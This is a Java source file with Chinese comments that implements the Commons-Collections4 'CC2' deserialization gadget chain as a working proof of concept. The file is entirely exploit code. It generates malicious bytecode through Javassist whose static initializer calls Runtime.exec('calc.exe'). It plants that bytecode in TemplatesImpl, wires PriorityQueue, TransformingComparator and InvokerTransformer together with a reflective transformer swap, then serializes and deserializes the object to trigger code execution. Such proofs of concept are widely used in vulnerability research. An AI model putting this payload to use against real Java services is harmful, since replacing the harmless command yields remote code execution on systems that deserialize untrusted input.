package org.example;

// ============================================================
// CC2.java - 最纯粹的 CC2 Gadget Chain 原始代码
// 环境要求：
//   - JDK 1.7+（实测 JDK 8 可用）
//   - commons-collections4 4.0
// ============================================================

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;
import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.ConstantTransformer;
import org.apache.commons.collections4.functors.InvokerTransformer;

//import org.apache.commons.collections4.Transformer;
//import org.apache.commons.collections4.comparators.TransformingComparator;
//import org.apache.commons.collections4.functors.ConstantTransformer;
//import org.apache.commons.collections4.functors.InvokerTransformer;

import java.io.*;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

/**
 * CC2 链：通过 PriorityQueue 反序列化入口 + TransformingComparator
 *        + InvokerTransformer 反射调用 TemplatesImpl.newTransformer()
 */
public class CC2 {

    // ----- 工具方法：通过反射修改 private 字段 -----
    private static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    // ----- 构造恶意字节码：继承 AbstractTranslet，
    //        在构造函数中插入命令执行 -----
    private static byte[] getMaliciousBytecode() throws Exception {
        // 获取 ClassPool（Javassist 的类池）
        ClassPool pool = ClassPool.getDefault();

        // 创建一个新类
        CtClass clazz = pool.makeClass("Evil" + System.nanoTime());

        // 设置父类为 AbstractTranslet —— 这是 TemplatesImpl 加载的必要条件
        String abstractTransletName = "com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet";
        clazz.setSuperclass(pool.get(abstractTransletName));

        // 在类的静态初始化块中插入恶意代码
        // 此代码将在类被实例化时执行
        String cmd = "java.lang.Runtime.getRuntime().exec(\"calc.exe\");";
        clazz.makeClassInitializer().insertBefore(cmd);

        // 转换为字节码数组
        return clazz.toBytecode();
    }

    // ============================================================
    // 主函数：构造完整 Payload 并触发执行
    // ============================================================
    public static void main(String[] args) throws Exception {
        // --------------------------------------------------------
        // 【Step 1】构造 TemplatesImpl（恶意类容器）
        // --------------------------------------------------------
        TemplatesImpl templates = new TemplatesImpl();

        // 注入恶意字节码到 _bytecodes 字段
        byte[] maliciousBytes = getMaliciousBytecode();
        setFieldValue(templates, "_bytecodes", new byte[][]{maliciousBytes});

        // _name 不能为 null，否则 TemplatesImpl 的 getTransletInstance() 会直接返回 null
        setFieldValue(templates, "_name", "EvilClass");

        // 可选：高版本 JDK 需要 _tfactory，此处直接给一个 TransformerFactoryImpl
        // 实际反序列化过程中可能自动赋值，显式赋值确保兼容性
        setFieldValue(templates, "_tfactory",
                new com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl());

        // --------------------------------------------------------
        // 【Step 2】构造 Gadget Chain
        // --------------------------------------------------------
        // 核心 Transformer：反射调用 TemplatesImpl 的 newTransformer() 方法
        InvokerTransformer invokerTransformer = new InvokerTransformer(
                "newTransformer",           // 方法名
                new Class[]{},               // 参数类型
                new Object[]{}               // 参数值
        );

        // 临时占位 Transformer：add 元素时先不触发真正的 InvokerTransformer，
        // 否则在 add 阶段就会尝试调用 newTransformer（此时 TemplatesImpl 还没准备好）
        Transformer placeholder = new ConstantTransformer(1);

        // 用 placeholder 构造 TransformingComparator
        TransformingComparator comparator = new TransformingComparator(placeholder);

        // --------------------------------------------------------
        // 【Step 3】构造 PriorityQueue
        // --------------------------------------------------------
        PriorityQueue<Object> queue = new PriorityQueue<>(2, comparator);

        // 添加两个元素（至少需要两个元素才能触发比较操作）
        // 注：这里传任意对象都可以，但为了保持类型一致性，直接传 templates
        queue.add(templates);
        queue.add(templates);

        // 【关键】add 操作完成后，通过反射将 placeholder 替换为真正的 invokerTransformer
        // 这样在反序列化时，执行到 comparator.compare() 时才会调用真正的 InvokerTransformer
        setFieldValue(comparator, "transformer", invokerTransformer);

        // 修改 queue 内部的 size 字段为 2（已经满足，add 之后自动为 2，非必须）
        setFieldValue(queue, "size", 2);

        // --------------------------------------------------------
        // 【Step 4】序列化 → 反序列化 → 触发 RCE
        // --------------------------------------------------------
        System.out.println("[*] 开始序列化 Payload...");
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(bos);
        oos.writeObject(queue);
        oos.close();
        byte[] payload = bos.toByteArray();

        System.out.println("[*] Payload 长度: " + payload.length);

        System.out.println("[*] 开始反序列化（触发漏洞）...");
        ByteArrayInputStream bis = new ByteArrayInputStream(payload);
        ObjectInputStream ois = new ObjectInputStream(bis);
        ois.readObject();

        System.out.println("[*] Done.");
    }
}
